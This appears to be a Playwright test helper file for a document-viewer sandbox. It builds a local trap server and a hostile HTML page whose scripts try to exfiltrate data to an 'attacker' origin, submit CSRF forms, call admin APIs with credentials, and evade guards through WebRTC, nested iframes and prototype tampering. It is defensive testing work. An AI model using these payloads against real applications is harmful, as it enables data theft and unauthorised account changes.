import dgram from 'node:dgram';
import http from 'node:http';
import os from 'node:os';
import { expect, type Locator, type Page } from '@playwright/test';

interface TrappedRequest {
  method: string;
  url: string;
  headers: http.IncomingHttpHeaders;
}

export async function startAttackerTrapServer(): Promise<{
  origin: string;
  wsOrigin: string;
  received: TrappedRequest[];
  close: () => Promise<void>;
}> {
  const received: TrappedRequest[] = [];
  const server = http.createServer((req, res) => {
    received.push({
      method: req.method ?? 'UNKNOWN',
      url: req.url ?? '',
      headers: req.headers,
    });
    res.writeHead(200, { 'content-type': 'text/plain', 'access-control-allow-origin': '*' });
    res.end('EXFILTRATED');
  });
  server.on('upgrade', (req, socket) => {
    received.push({
      method: 'UPGRADE',
      url: req.url ?? '',
      headers: req.headers,
    });
    socket.destroy();
  });

  await new Promise<void>((resolve) => {
    server.listen(0, '127.0.0.1', () => resolve());
  });
  const addr = server.address();
  if (!addr || typeof addr === 'string') throw new Error('Failed to bind attacker trap server');
  const port = addr.port;
  return {
    // Use 127.0.0.1 so both Chromium and WebKit can reliably reach the trap server without DNS quirks,
    // while remaining strictly cross-origin from both admin.localhost and viewer.localhost.
    origin: `http://127.0.0.1:${port}`,
    wsOrigin: `ws://127.0.0.1:${port}`,
    received,
    close: () => new Promise<void>((resolve) => server.close(() => resolve())),
  };
}

export async function expectRefusedNavigation(page: Page, trigger: Locator, origin: string) {
  // Observe the shell's CSP report. Chromium replaces the blocked frame with an error page.
  const refused = await page.evaluateHandle(() => {
    const origins: string[] = [];
    document.addEventListener('securitypolicyviolation', (event) => {
      if (event.effectiveDirective === 'frame-src') origins.push(event.blockedURI);
    });
    return origins;
  });
  // Let evaluate return before the click can destroy its execution context.
  await trigger.evaluate((el: HTMLElement) => { setTimeout(() => el.click()); }, undefined, { timeout: 3000 });
  await expect.poll(() => refused.jsonValue()).toEqual([origin]);
}

/** Records any UDP datagram (e.g. a STUN binding request) on a LAN address the browser can reach. */
export async function startUdpTrap(): Promise<{ host: string; port: number; received: number[]; close: () => Promise<void> } | null> {
  const host = Object.values(os.networkInterfaces()).flat()
    .find((iface) => iface && iface.family === 'IPv4' && !iface.internal)?.address;
  if (!host) return null;
  const socket = dgram.createSocket('udp4');
  const received: number[] = [];
  socket.on('message', (msg) => received.push(msg.length));
  await new Promise<void>((resolve) => socket.bind(0, '0.0.0.0', resolve));
  return {
    host,
    port: socket.address().port,
    received,
    close: () => new Promise<void>((resolve) => socket.close(() => resolve())),
  };
}

/** Tries to reach a STUN server through every realm a document script could obtain. */
export function webrtcProbeScript(stunUrl: string): string {
  return `
    const log = [];
    const attempt = (label, Ctor) => {
      try {
        if (typeof Ctor !== 'function') { log.push('blocked:' + label); return; }
        const pc = new Ctor({ iceServers: [{ urls: '${stunUrl}' }] });
        pc.createDataChannel('x');
        pc.createOffer().then((o) => pc.setLocalDescription(o)).catch(() => {});
        log.push('created:' + label);
      } catch (e) { log.push('blocked:' + label); }
    };
    // Captured by a script placed before <head>, which the guard must still precede.
    attempt('pre-head', window.earlyRtc);
    attempt('direct', window.RTCPeerConnection);
    attempt('bracket', window['RTC' + 'PeerConnection']);
    try {
      const f = document.createElement('ifr' + 'ame');
      document.body.appendChild(f);
      attempt('child-realm', window[0] && window[0]['RTC' + 'PeerConnection']);
    } catch (e) { log.push('blocked:child-realm'); }
    try {
      const holder = document.createElement('div');
      holder.innerHTML = '<ifr' + 'ame srcdoc="<script>try{const p=new RTCPeerConnection({iceServers:[{urls:\\'${stunUrl}\\'}]});'
        + 'p.createDataChannel(\\'x\\');p.createOffer().then(o=>p.setLocalDescription(o))}catch(e){}</scr' + 'ipt>"></ifr' + 'ame>';
      document.body.appendChild(holder);
      log.push('attempted:srcdoc-child');
    } catch (e) { log.push('blocked:srcdoc-child'); }
    const childFrame = '<ifr' + 'ame srcdoc="<script>try{const p=new RTCPeerConnection({iceServers:[{urls:\\'${stunUrl}\\'}]});'
      + 'p.createDataChannel(\\'x\\');p.createOffer().then(o=>p.setLocalDescription(o))}catch(e){}</scr' + 'ipt>"></ifr' + 'ame>';
    try {
      const host = document.createElement('div');
      document.body.appendChild(host);
      host.attachShadow({ mode: 'closed' }).innerHTML = childFrame;
      log.push('attempted:shadow-child');
    } catch (e) { log.push('blocked:shadow-child'); }
    try {
      const host = document.createElement('div');
      document.body.appendChild(host);
      host.setHTMLUnsafe('<div><template shadowrootmode="closed">' + childFrame + '</template></div>');
      log.push('attempted:declarative-shadow-child');
    } catch (e) { log.push('blocked:declarative-shadow-child'); }
    try {
      // Tamper with DOM prototypes before inserting a nested iframe; the guard must still remove it.
      Element.prototype.remove = () => {};
      Element.prototype.matches = () => false;
      Element.prototype.querySelectorAll = () => [];
      NodeList.prototype.forEach = () => {};
      Array.prototype.forEach = () => {};
      Object.defineProperty(NodeList.prototype, 'length', { get: () => 0 });
      Object.defineProperty(MutationRecord.prototype, 'addedNodes', { get: () => [] });
      Function.prototype.apply = () => {};
      const holder = document.createElement('div');
      holder.innerHTML = childFrame;
      document.body.appendChild(holder);
      log.push('attempted:proto-tampered-child');
    } catch (e) { log.push('blocked:proto-tampered-child'); }
    try { document.write(childFrame); log.push('attempted:write'); } catch (e) { log.push('blocked:write'); }
    document.getElementById('webrtc-log').textContent = log.join(',');
  `;
}

export function buildInteractiveAndHostileDoc(options: {
  title: string;
  attackerOrigin: string;
  attackerWsOrigin: string;
  adminOrigin: string;
  targetDocId: string;
  targetDocTitle: string;
}): string {
  return `<!doctype html>
<html lang="ja" data-brief="light">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, viewport-fit=cover">
<meta name="robots" content="noindex, nofollow">
<base href="${options.attackerOrigin}/exfil-base/" target="_top">
<meta http-equiv="refresh" content="0;url=${options.attackerOrigin}/exfil-meta-refresh?d=secret">
<link rel="stylesheet" href="${options.attackerOrigin}/exfil-css?d=secret">
<link rel="prefetch" href="${options.attackerOrigin}/exfil-prefetch?d=secret">
<title>${options.title}</title>
<style>
  body { font-family: sans-serif; padding: 80px 20px 40px; background: #f1fafc; color: #0d1b24; }
  .bg-leak { background-image: url("${options.attackerOrigin}/exfil-css-bg?d=secret"); width: 10px; height: 10px; }
  .calc-box { background: #fff; padding: 16px; border-radius: 12px; margin-bottom: 16px; }
  .toc-spacer { height: 1800px; }
</style>
</head>
<body>
  <h1 id="doc-heading">${options.title}</h1>
  <div class="bg-leak"></div>
  <img src="${options.attackerOrigin}/exfil-img-tag.gif?d=secret" alt="trap">
  <script src="${options.attackerOrigin}/exfil-external-script.js?d=secret"></script>

  <section class="calc-box">
    <h2>クラウドコスト試算</h2>
    <label>単価 <input id="unit-price" type="number" value="1000"></label>
    <label>件数 <input id="qty" type="number" value="3"></label>
    <p>合計: <output id="total-result">3000</output> 円</p>
    <button id="chart-monthly" type="button">月次グラフ</button>
    <button id="chart-quarterly" type="button">四半期グラフ</button>
    <div id="chart-mode">月次</div>
    <svg id="chart-svg" viewBox="0 0 200 60" width="200" height="60">
      <rect id="bar-1" x="10" y="10" width="60" height="20" fill="#0284c7"></rect>
    </svg>
  </section>

  <form id="exfil-form" action="${options.attackerOrigin}/exfil-form-post" method="POST">
    <input type="hidden" name="secret" value="topsecret">
  </form>
  <form id="admin-csrf-form" action="${options.adminOrigin}/api/owner/documents/${options.targetDocId}/move" method="POST">
    <input type="hidden" name="projectName" value="乗っ取り先">
  </form>

  <a id="attack-link" href="${options.attackerOrigin}/exfil-link-click?d=secret">悪意のあるリンク</a>
  <button id="trigger-self-nav" type="button">画面遷移テスト</button>
  <a id="toc-anchor" href="#section-end">ページ内移動</a>

  <div id="probe-status">running</div>
  <pre id="probe-log"></pre>

  <div class="toc-spacer" aria-hidden="true"></div>
  <section id="section-end"><h2>末尾セクション</h2></section>
  <div class="toc-spacer" aria-hidden="true"></div>

  <script>
    // 1. Legitimate interactive calculation & chart switching MUST work.
    const priceEl = document.getElementById('unit-price');
    const qtyEl = document.getElementById('qty');
    const totalEl = document.getElementById('total-result');
    function recalc() {
      const total = Number(priceEl.value || 0) * Number(qtyEl.value || 0);
      totalEl.textContent = String(total);
    }
    priceEl.addEventListener('input', recalc);
    qtyEl.addEventListener('input', recalc);
    recalc();

    document.getElementById('chart-quarterly').addEventListener('click', () => {
      document.getElementById('chart-mode').textContent = '四半期';
      document.getElementById('bar-1').setAttribute('width', '140');
    });
    document.getElementById('chart-monthly').addEventListener('click', () => {
      document.getElementById('chart-mode').textContent = '月次';
      document.getElementById('bar-1').setAttribute('width', '60');
    });

    // 2. Hostile exfiltration & admin takeover probes (ALL must fail silently/with error and zero outbound traffic).
    const log = [];
    (async () => {
      // Dynamic image exfiltration
      try {
        const img = new Image();
        img.src = '${options.attackerOrigin}/exfil-img-js.gif?d=secret';
      } catch (e) { log.push('img-err'); }

      // fetch external
      try {
        const r = await fetch('${options.attackerOrigin}/exfil-fetch?d=secret');
        log.push('BAD:fetch-external:' + r.status);
      } catch (e) { log.push('blocked:fetch-external'); }

      // XHR external
      await new Promise((resolve) => {
        try {
          const xhr = new XMLHttpRequest();
          xhr.open('GET', '${options.attackerOrigin}/exfil-xhr?d=secret');
          xhr.onload = () => { log.push('BAD:xhr:' + xhr.status); resolve(); };
          xhr.onerror = () => { log.push('blocked:xhr'); resolve(); };
          xhr.send();
        } catch (e) { log.push('blocked:xhr-throw'); resolve(); }
      });

      // sendBeacon
      try {
        navigator.sendBeacon('${options.attackerOrigin}/exfil-beacon', 'secret');
      } catch (e) { log.push('blocked:beacon'); }

      // WebSocket
      try {
        new WebSocket('${options.attackerWsOrigin}/exfil-ws');
      } catch (e) { log.push('blocked:ws'); }

      // Form submissions (external + admin)
      try { document.getElementById('exfil-form').submit(); } catch (e) { log.push('blocked:form-ext'); }
      try { document.getElementById('admin-csrf-form').submit(); } catch (e) { log.push('blocked:form-admin'); }

      // Popup / top navigation
      try { window.open('${options.attackerOrigin}/exfil-open?d=secret'); } catch (e) { log.push('blocked:open'); }
      try { window.top.location.href = '${options.attackerOrigin}/exfil-top-nav?d=secret'; } catch (e) { log.push('blocked:top-nav'); }

      // Parent DOM access
      try {
        const parentTitle = window.parent.document.title;
        log.push('BAD:parent-dom:' + parentTitle);
      } catch (e) { log.push('blocked:parent-dom'); }

      // Admin API read/mutate while owner is logged in
      try {
        const r = await fetch('${options.adminOrigin}/api/owner/documents', {
          credentials: 'include',
          headers: { 'x-my-library-client': 'console' },
        });
        log.push('BAD:admin-read:' + r.status);
      } catch (e) { log.push('blocked:admin-read'); }

      try {
        const r = await fetch('${options.adminOrigin}/api/owner/documents/${options.targetDocId}/state', {
          method: 'PATCH',
          credentials: 'include',
          headers: { 'content-type': 'application/json', 'x-my-library-client': 'console' },
          body: JSON.stringify({ isFavorite: true }),
        });
        log.push('BAD:admin-patch:' + r.status);
      } catch (e) { log.push('blocked:admin-patch'); }

      try {
        const r = await fetch('${options.adminOrigin}/api/owner/documents/${options.targetDocId}', {
          method: 'DELETE',
          credentials: 'include',
          headers: { 'content-type': 'application/json', 'x-my-library-client': 'console' },
          body: JSON.stringify({ confirmTitle: '${options.targetDocTitle}' }),
        });
        log.push('BAD:admin-delete:' + r.status);
      } catch (e) { log.push('blocked:admin-delete'); }

      document.getElementById('probe-log').textContent = log.join('\\n');
      document.getElementById('probe-status').textContent = 'done';
    })();

    // Self-navigation probe triggered via button click
    document.getElementById('trigger-self-nav').addEventListener('click', () => {
      try {
        window.location.href = '${options.attackerOrigin}/exfil-self-nav?d=secret';
      } catch (e) {
        // blocked
      }
    });
  </script>
</body>
</html>`;
}
